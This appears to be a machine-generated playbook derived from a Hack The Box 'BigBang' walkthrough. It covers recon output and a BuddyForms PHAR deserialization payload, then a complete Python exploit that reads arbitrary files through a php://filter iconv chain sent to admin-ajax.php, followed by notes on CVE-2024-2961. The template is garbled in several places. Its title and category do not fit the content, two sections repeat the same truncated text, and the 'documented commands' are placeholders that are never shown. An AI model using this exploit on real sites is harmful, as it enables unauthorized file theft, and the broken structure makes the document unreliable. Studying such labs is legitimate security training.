# Paths to files

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A9DF2B442DC63012`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Hard/BigBang/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/BigBang/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Page check Then we can get the login page The plugins buddyforms 2.7.7 seems to be vulnerable BuddyForms <= 2.7.7 - PHAR Deserialization https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/buddyforms/buddyforms-277-phar-deserialization There is a poc blog from Joshua Martinelle https://medium.com/tenable-techblog/wordpress-buddyforms-plugin-unauthenticated-insecure-deserialization-cve-2023-26326-3becb5575ed8 We get the valid following payload phar%253a%252f%252f..%252fwp-content%252fuploads%252f2023%252f03%252fpayload.phar In this place, http://blog.bigbang.htb/wp-content/uploads/ would be interesting here. From http://blog.bigbang.htb/?p=1, we can check the valid user root And there is a sample page from http://blog.bigbang.htb/?page_id=2 And there is a dashboard link http://blog.bigbang.htb/wp-admin/ <?php $data = file_get_contents($_POST['file']); echo "F

## Concept

1, Recon Page check Then we can get the login page The plugins buddyforms 2.7.7 seems to be vulnerable BuddyForms <= 2.7.7 - PHAR Deserialization https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/buddyforms/buddyforms-277-phar-deserialization There is a poc blog from Joshua Martinelle https://medium.com/tenable-techblog/wordpress-buddyforms-plugin-unauthenticated-insecure-deserialization-cve-2023-26326-3becb5575ed8 We get the valid following payload phar%253a%252f%252f..%252fwp-content%252fuploads%252f2023%252f03%252fpayload.phar In this place, http://blog.bigbang.htb/wp-content/uploads/ would be interesting here. From http://blog.bigbang.htb/?p=1, we can check the valid user root And there is a sample page from http://blog.bigbang.htb/?page_id=2 And there is a dashboard link http://blog.bigbang.htb/wp-admin/ <?php $data = file_get_contents($_POST['file']); echo "F

## Objective

Reproduce the documented solution for Paths to files and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

ffuf, burpsuite, curl, netcat, python, pwntools, checksec, file, git, docker, jadx

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 d4:15:77:1e:82:2b:2f:f1:cc:96:c6:28:c1:86:6b:3f (ECDSA)
|_  256 6c:42:60:7b:ba:ba:67:24:0f:0c:ac:5d:be:92:0c:66 (ED25519)
80/tcp open  http    Apache httpd 2.4.62
|_http-title: Did not follow redirect to http://blog.bigbang.htb/
|_http-server-header: Apache/2.4.62 (Debian)
Service Info: Host: blog.bigbang.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** whatweb http://blog.bigbang.htb/ 
http://blog.bigbang.htb/ [200 OK] Apache[2.4.62], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.62 (Debian)], IP[{target_ip}], JQuery[3.7.1], MetaGenerator[WordPress 6.5.4], PHP[8.3.2], PasswordField[pwd], Script[importmap,module,text/html,text/javascript], Title[BigBang], UncommonHeaders[link], WordPress[6.5.4], X-Powered-By[PHP/8.3.2]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** .htaccess               [Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 12ms]
.hta                    [Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 12ms]
.htpasswd               [Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 2313ms]
index.php               [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 339ms]
server-status           [Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 18ms]
wp-content              [Status: 301, Size: 325, Words: 20, Lines: 10, Duration: 17ms]
wp-admin                [Status: 301, Size: 323, Words: 20, Lines: 10, Duration: 18ms]
wp-includes             [Status: 301, Size: 326, Words: 20, Lines: 10, Duration: 19ms]
xmlrpc.php              [Status: 405, Size: 42, Words: 6, Lines: 1, Duration: 367ms]
                        [Status: 200, Size: 231897, Words: 10631, Lines: 2717, Duration: 552ms]
:: Progress: [4614/4614] :: Job [1/1] :: 32 req/sec :: Duration: [0:00:10] :: Errors: 0 ::

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** [+] Headers
 | Interesting Entries:
 |  - Server: Apache/2.4.62 (Debian)
 |  - X-Powered-By: PHP/8.3.2
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://blog.bigbang.htb/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://blog.bigbang.htb/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://blog.bigbang.htb/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://blog.bigbang.htb/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iploc

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```text
LFI.py
import requests
import sys
import time
import json

if len(sys.argv) != 2:
    print("Usage: python LFI.py ")
    sys.exit(1)

file_to_read = sys.argv[1]

url = "http://blog.bigbang.htb/wp-admin/admin-ajax.php"
headers = {
    "Content-Type": "application/x-www-form-urlencoded",
}

data = (
    "action=upload_image_from_url&id=1&accepted_files=image/gif&url="
    f"php://filter/convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.CP869.UTF-32|convert.iconv.MACUK.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.8859_3.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.CSGB2312.UTF-32|convert.iconv.IBM-1161.IBM932|convert.iconv.GB13000.UTF16BE|convert.iconv.864.UTF-32LE|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.CSA_T500.UTF-32|convert.iconv.CP857.ISO-2022-JP-3|convert.iconv.ISO2022JP2.CP775|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.8859_3.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4|convert.base64-decode|convert.base64-encode|convert.iconv.855.UTF7|convert.base64-decode/resource={file_to_read}"
)

try:
    response = requests.post(url, headers=headers, data=data)
    if response.status_code == 200:
        result = response.json()
        if result.get("status") == "OK":
            file_url = result.get("response")
            if file_url.endswith(".png"):
                print(f"PNG URL: {file_url}")
                try:
                    file_response = requests.get(file_url)
                    if file_response.status_code == 200:
                        print("File Contents:")
                        print(file_response.text)
                    else:
                        print(f"Failed to retrieve file. Status code: {file_response.status_code}")
                except Exception as e:
                    print(f"An error occurred while fetching the file: {e}")

        else:
            print("Error: Status is not OK")
    else:
        print(f"Error: Received status code {response.status_code}")

except Exception as e:
    print(f"An error occurred: {e}")
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
CVE-2024-2961 是一个影响 GNU C 库（glibc）中 iconv() 函数的缓冲区溢出漏洞。该漏洞存在于 glibc 2.39 及更早版本中。 
KYLINOS.CN
因此，所有使用这些受影响 glibc 版本的系统都可能受到该漏洞的影响。为防止潜在的安全风险，建议将 glibc 升级至 2.40 或更高版本。

CVE-2024-2961 是一个存在于 glibc 库的 iconv() 函数中的缓冲区溢出漏洞。该漏洞自 2000 年起存在，影响所有使用受影响 glibc 版本的系统。在 PHP 环境中，如果 PHP 使用了受影响的 glibc 版本，并且应用程序调用了 iconv() 函数或使用了相关的字符集转换功能，可能会受到该漏洞的影响。因此，受影响的 PHP 版本并不取决于 PHP 本身的版本，而是取决于底层系统中 glibc 的版本。如果系统中的 glibc 版本存在该漏洞，那么在该系统上运行的所有 PHP 版本都有可能受到影响。

需要注意的是，成功利用该漏洞需要特定的前提条件，包括对输入和输出字符集的控制，以及对输入数据的部分控制。因此，虽然理论上所有使用受影响 glibc 版本的 PHP 环境都可能受到影响，但实际利用的可能性取决于具体的应用场景和代码实现。

POC:https://github.com/ambionics/cnext-exploits.git
Blog:https://www.ambionics.io/blog/iconv-cve-2024-2961-p1

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Hard/BigBang/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Hard/BigBang/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
